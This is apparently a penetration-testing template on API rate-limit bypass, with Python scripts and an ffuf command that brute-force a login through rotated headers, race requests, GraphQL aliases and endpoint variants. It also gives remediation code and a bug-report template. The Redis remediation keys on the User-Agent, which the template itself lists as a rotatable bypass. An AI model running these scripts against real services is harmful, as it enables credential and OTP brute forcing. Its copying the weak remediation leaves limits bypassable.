# API Rate Limit Bypass PoC Template

## Vulnerability Overview

**Vulnerability Type:** Rate Limiting Bypass  
**Severity:** Medium to High  
**CVSS 3.1 Score:** 6.5 (Medium)  
**CVSS Vector:** CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N  
**CWE:** CWE-770 (Allocation of Resources Without Limits or Throttling)  

## Description

Rate limiting bypass vulnerabilities allow attackers to exceed the intended number of requests, enabling brute force attacks, data enumeration, resource exhaustion, and abuse of expensive operations.

## Common Bypass Techniques

### 1. Header Manipulation

**Bypass via X-Forwarded-For:**
```python
import requests

url = "https://api.target.com/login"

# Normal request (rate limited)
for i in range(100):
    r = requests.post(url, data={"user": "admin", "pass": f"pass{i}"})
    print(f"Attempt {i}: {r.status_code}")
    # After 5 attempts: 429 Too Many Requests

# Bypass: Rotate X-Forwarded-For header
for i in range(100):
    headers = {"X-Forwarded-For": f"1.2.3.{i}"}
    r = requests.post(url, data={"user": "admin", "pass": f"pass{i}"}, headers=headers)
    print(f"Attempt {i}: {r.status_code}")
    # No rate limit applied!
```

**Other headers to test:**
```python
bypass_headers = [
    {"X-Forwarded-For": "1.2.3.4"},
    {"X-Forwarded-Host": "1.2.3.4"},
    {"X-Forwarded": "1.2.3.4"},
    {"X-Remote-IP": "1.2.3.4"},
    {"X-Remote-Addr": "1.2.3.4"},
    {"X-Client-IP": "1.2.3.4"},
    {"X-Real-IP": "1.2.3.4"},
    {"Client-IP": "1.2.3.4"},
    {"True-Client-IP": "1.2.3.4"},
    {"X-Originating-IP": "1.2.3.4"},
    {"Forwarded-For": "1.2.3.4"},
    {"CF-Connecting-IP": "1.2.3.4"},
]

for header in bypass_headers:
    r = requests.post(url, data=payload, headers=header)
    if r.status_code != 429:
        print(f"[+] Bypass successful with: {header}")
```

### 2. Case Manipulation

```python
# If rate limit is case-sensitive
endpoints = [
    "/api/login",
    "/API/login",
    "/api/LOGIN",
    "/Api/Login",
    "/api/login/",
    "/api/login//",
    "/api//login"
]

for endpoint in endpoints:
    r = requests.post(f"https://target.com{endpoint}", data=payload)
    print(f"{endpoint}: {r.status_code}")
```

### 3. HTTP Method Manipulation

```python
# Try different HTTP methods
import requests

url = "https://api.target.com/api/user/123"

methods = [
    ('GET', requests.get),
    ('POST', requests.post),
    ('PUT', requests.put),
    ('DELETE', requests.delete),
    ('PATCH', requests.patch),
    ('HEAD', requests.head),
    ('OPTIONS', requests.options)
]

for method_name, method_func in methods:
    r = method_func(url)
    print(f"{method_name}: {r.status_code}")
    # Some methods may bypass rate limit
```

### 4. Parameter Pollution

```python
# Add dummy parameters to bypass cache-based rate limiting
for i in range(100):
    params = {
        "email": "target@example.com",
        f"dummy{i}": i,  # Unique parameter
        "timestamp": int(time.time())
    }
    r = requests.post(url, data=params)
```

### 5. Null Byte Injection

```python
# Add null bytes to endpoint
urls = [
    "https://api.target.com/login",
    "https://api.target.com/login%00",
    "https://api.target.com/login%00.jpg",
    "https://api.target.com/login%20",
    "https://api.target.com/login%0a",
    "https://api.target.com/login%0d",
    "https://api.target.com/login%09"
]

for test_url in urls:
    r = requests.post(test_url, data=payload)
    if r.status_code != 429:
        print(f"[+] Bypass: {test_url}")
```

### 6. Race Condition (Concurrent Requests)

```python
import concurrent.futures
import requests

def send_request(i):
    """Send single request"""
    r = requests.post(url, data={"email": f"test{i}@example.com"})
    return r.status_code

# Send 100 requests simultaneously
with concurrent.futures.ThreadPoolExecutor(max_workers=50) as executor:
    futures = [executor.submit(send_request, i) for i in range(100)]
    
    results = [f.result() for f in concurrent.futures.as_completed(futures)]
    
    success = results.count(200)
    rate_limited = results.count(429)
    
    print(f"Success: {success}, Rate Limited: {rate_limited}")
```

### 7. Session/Cookie Rotation

```python
# Create multiple sessions to bypass user-based rate limiting
sessions = [requests.Session() for _ in range(10)]

for i in range(100):
    session = sessions[i % 10]  # Rotate through sessions
    r = session.post(url, data=payload)
    print(f"Request {i} via session {i % 10}: {r.status_code}")
```

### 8. User-Agent Rotation

```python
user_agents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/91.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) Safari/605.1",
    "Mozilla/5.0 (X11; Linux x86_64) Firefox/89.0",
    # ... add 100+ user agents
]

for i, ua in enumerate(user_agents):
    headers = {"User-Agent": ua}
    r = requests.post(url, data=payload, headers=headers)
    print(f"Attempt {i}: {r.status_code}")
```

### 9. GraphQL Alias Abuse

```python
# Bypass GraphQL rate limits via aliases
query = """
query MultipleRequests {
"""

for i in range(1000):
    query += f"""
    req{i}: user(id: {i}) {{
        id
        email
    }}
    """

query += "}"

# Single request fetches 1000 users
r = requests.post(
    "https://api.target.com/graphql",
    json={"query": query}
)
```

### 10. IPv6 to IPv4 Fallback

```python
import socket

# Force IPv6 connection
s = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
s.connect(("2606:2800:220:1:248:1893:25c8:1946", 80))  # IPv6 address

# May bypass IPv4-based rate limiting
```

## Comprehensive Bypass Testing Script

```python
import requests
import time
import concurrent.futures
from itertools import cycle

class RateLimitBypassTester:
    def __init__(self, target_url):
        self.url = target_url
        self.baseline_requests = 10
        self.test_requests = 100
    
    def test_baseline(self):
        """Determine normal rate limit"""
        print("[*] Testing baseline rate limit...")
        
        for i in range(self.baseline_requests):
            r = requests.post(self.url, data={"test": i})
            print(f"  Request {i+1}: {r.status_code}")
            
            if r.status_code == 429:
                print(f"[!] Rate limited after {i+1} requests")
                return i+1
        
        print("[*] No rate limit detected in baseline test")
        return None
    
    def test_header_bypass(self):
        """Test X-Forwarded-For bypass"""
        print("\n[*] Testing X-Forwarded-For bypass...")
        
        success_count = 0
        
        for i in range(self.test_requests):
            headers = {"X-Forwarded-For": f"10.0.{i//256}.{i%256}"}
            r = requests.post(self.url, data={"test": i}, headers=headers)
            
            if r.status_code == 200:
                success_count += 1
            elif r.status_code == 429:
                print(f"[!] Rate limited at request {i+1}")
                break
        
        print(f"[+] Successful requests: {success_count}/{self.test_requests}")
        return success_count > self.baseline_requests
    
    def test_case_manipulation(self):
        """Test case-sensitive endpoint bypass"""
        print("\n[*] Testing case manipulation bypass...")
        
        variations = [
            self.url,
            self.url.upper(),
            self.url.lower(),
            self.url.replace('/api/', '/API/'),
            self.url + '/',
            self.url + '//'
        ]
        
        for variation in variations:
            r = requests.post(variation, data={"test": 1})
            if r.status_code == 200:
                print(f"[+] Working endpoint: {variation}")
    
    def test_race_condition(self):
        """Test concurrent request bypass"""
        print("\n[*] Testing race condition bypass...")
        
        def send_request(i):
            return requests.post(self.url, data={"test": i}).status_code
        
        with concurrent.futures.ThreadPoolExecutor(max_workers=50) as executor:
            futures = [executor.submit(send_request, i) for i in range(self.test_requests)]
            results = [f.result() for f in concurrent.futures.as_completed(futures)]
        
        success = results.count(200)
        print(f"[+] Successful concurrent requests: {success}/{self.test_requests}")
        
        return success > self.baseline_requests
    
    def test_param_pollution(self):
        """Test parameter pollution bypass"""
        print("\n[*] Testing parameter pollution bypass...")
        
        success_count = 0
        
        for i in range(self.test_requests):
            params = {
                "email": "test@example.com",
                f"bypass{i}": i,
                "timestamp": int(time.time() * 1000)
            }
            
            r = requests.post(self.url, data=params)
            
            if r.status_code == 200:
                success_count += 1
            elif r.status_code == 429:
                print(f"[!] Rate limited at request {i+1}")
                break
        
        print(f"[+] Successful requests: {success_count}/{self.test_requests}")
        return success_count > self.baseline_requests
    
    def run_all_tests(self):
        """Run all bypass tests"""
        print(f"\n{'='*60}")
        print(f"Rate Limit Bypass Testing: {self.url}")
        print(f"{'='*60}")
        
        baseline = self.test_baseline()
        
        results = {
            "Header Bypass": self.test_header_bypass(),
            "Case Manipulation": self.test_case_manipulation(),
            "Race Condition": self.test_race_condition(),
            "Parameter Pollution": self.test_param_pollution()
        }
        
        print(f"\n{'='*60}")
        print("Results Summary:")
        print(f"{'='*60}")
        
        for test, success in results.items():
            status = "✅ BYPASSED" if success else "❌ BLOCKED"
            print(f"{test}: {status}")
        
        return results

# Run tests
tester = RateLimitBypassTester("https://api.target.com/register")
results = tester.run_all_tests()
```

## Impact Assessment

**Confidentiality:** Medium - Enables data enumeration  
**Integrity:** Medium - Enables brute force attacks  
**Availability:** High - Resource exhaustion possible

**Attack Scenarios:**
- Credential brute forcing (login, 2FA bypass)
- Data enumeration (user IDs, emails, invoices)
- Resource exhaustion (DDoS amplification)
- Coupon/promo code brute forcing
- OTP code brute forcing

## Remediation

### 1. Implement Multi-Layer Rate Limiting

```python
from flask_limiter import Limiter
from flask_limiter.util import get_remote_address

# Multiple rate limit tiers
limiter = Limiter(
    app,
    key_func=get_remote_address,
    default_limits=["200 per day", "50 per hour"]
)

@app.route("/api/login", methods=["POST"])
@limiter.limit("5 per minute")  # Endpoint-specific
def login():
    # Don't trust X-Forwarded-For without validation
    ip = request.environ.get('REMOTE_ADDR')
    # ... login logic
```

### 2. Use Distributed Rate Limiting (Redis)

```python
import redis
from datetime import timedelta

redis_client = redis.StrictRedis(host='localhost', port=6379)

def rate_limit(key, limit=10, window=60):
    """Redis-based rate limiting"""
    
    current = redis_client.get(key)
    
    if current and int(current) >= limit:
        return False  # Rate limited
    
    pipe = redis_client.pipeline()
    pipe.incr(key)
    pipe.expire(key, window)
    pipe.execute()
    
    return True  # Allowed

@app.route("/api/endpoint", methods=["POST"])
def endpoint():
    # Rate limit by IP + User-Agent + Endpoint
    ip = request.environ.get('REMOTE_ADDR')
    ua = request.headers.get('User-Agent', '')
    key = f"ratelimit:{ip}:{ua}:/api/endpoint"
    
    if not rate_limit(key, limit=10, window=60):
        return jsonify({"error": "Rate limit exceeded"}), 429
```

### 3. Implement CAPTCHA After Threshold

```python
@app.route("/api/login", methods=["POST"])
def login():
    ip = request.environ['REMOTE_ADDR']
    attempts = redis_client.get(f"login_attempts:{ip}") or 0
    
    # After 3 failed attempts, require CAPTCHA
    if int(attempts) >= 3:
        if not verify_captcha(request.form.get('captcha')):
            return jsonify({"error": "Invalid CAPTCHA"}), 403
    
    # ... login logic
```

### 4. Never Trust Client Headers

```python
# DON'T (Vulnerable)
ip = request.headers.get('X-Forwarded-For', request.remote_addr)

# DO (Secure)
# Only use X-Forwarded-For if behind trusted proxy
if request.environ.get('HTTP_X_FORWARDED_FOR'):
    # Verify proxy
    if request.environ.get('REMOTE_ADDR') in TRUSTED_PROXIES:
        ip = request.environ['HTTP_X_FORWARDED_FOR'].split(',')[0]
    else:
        ip = request.environ['REMOTE_ADDR']
else:
    ip = request.environ['REMOTE_ADDR']
```

## Testing Tools

```bash
# ffuf with rate limit testing
ffuf -u https://api.target.com/login \
     -X POST \
     -H "X-Forwarded-For: FUZZ" \
     -w ips.txt \
     -d "user=admin&pass=test" \
     -mc 200

# Burp Intruder for header fuzzing
# Configure multiple insertion points for header values

# Custom Python script (see above)
python3 rate_limit_tester.py --url https://api.target.com/login
```

## References

- **OWASP Rate Limiting:** https://cheatsheetseries.owasp.org/cheatsheets/Denial_of_Service_Cheat_Sheet.html
- **CWE-770:** https://cwe.mitre.org/data/definitions/770.html

## Report Template

```markdown
**Title:** Rate Limit Bypass via X-Forwarded-For Header Manipulation

**Severity:** Medium (CVSS 6.5)

**Description:**
The API endpoint /api/login trusts the X-Forwarded-For header for rate limiting,
allowing attackers to bypass rate limits by rotating IP addresses in the header.

**Steps to Reproduce:**
1. Send 10 POST requests to /api/login
2. Observe rate limiting after 5 requests (429 status)
3. Add X-Forwarded-For header with rotating IPs
4. Successfully send 100+ requests without rate limiting

**Impact:**
- Credential brute forcing enabled
- OTP code brute forcing possible
- Resource exhaustion attacks

**Proof of Concept:**
[Include Python script]

**Remediation:**
1. Never trust X-Forwarded-For without validation
2. Implement Redis-based distributed rate limiting
3. Add CAPTCHA after failed attempts
4. Use multiple rate limit keys (IP + User-Agent + Session)
```

---

**Template Version:** 1.0  
**Last Updated:** 2025-01-XX  
**Author:** Glasseye Security Research
